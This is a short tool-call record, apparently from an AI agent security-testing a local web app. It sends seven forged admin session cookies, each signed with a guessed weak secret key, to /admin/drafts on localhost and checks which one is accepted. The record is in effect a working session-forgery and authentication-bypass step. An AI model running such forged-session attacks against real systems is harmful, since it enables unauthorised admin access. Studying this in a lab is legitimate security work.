# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"用 7 个弱密钥伪造的 admin 会话依次请求 /admin/drafts，观察是否被接受（排除已登录页 1847）","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"exclude-size":"1847","fuzztag":true,"headers":{"Cookie":"session={{params(c)}}"},"max-body-size":800,"method":"GET","timeout":10,"url":"http://127.0.0.1:5003/admin/drafts","variables":{"c":["eJyrVopPK0otzlCyKikqTdVRis9MUbJSqlACskqLU4sgXEOlWgAPrQyp.dKlK2O92-jmTT-WvipxmNAyAUM0","eJyrVopPK0otzlCyKikqTdVRis9MUbJSqlACskqLU4sgXEOlWgAPrQyp.d829VZhkPPp2QwBVgcKWO6CuR7w","eJyrVopPK0otzlCyKikqTdVRis9MUbJSqlACskqLU4sgXEOlWgAPrQyp.qnHJOLa2AGlwws8hhGMSsKKsSe0","eJyrVopPK0otzlCyKikqTdVRis9MUbJSqlACskqLU4sgXEOlWgAPrQyp.B1NYxK_ec0cGyHMK0cyOj2ebgRs","eJyrVopPK0otzlCyKikqTdVRis9MUbJSqlACskqLU4sgXEOlWgAPrQyp.z0OB_yWfyRl8PyzsOZswdOjsAgE","eJyrVopPK0otzlCyKikqTdVRis9MUbJSqlACskqLU4sgXEOlWgAPrQyp.BA-AoQbSVwlAdUX--SGdQO3r25Y","eJyrVopPK0otzlCyKikqTdVRis9MUbJSqlACskqLU4sgXEOlWgAPrQyp.fBOjEc9izhEMXji7Hjgd8LBbrp0"]}},"identifier":"verify_forged_admin_sessions"}
```

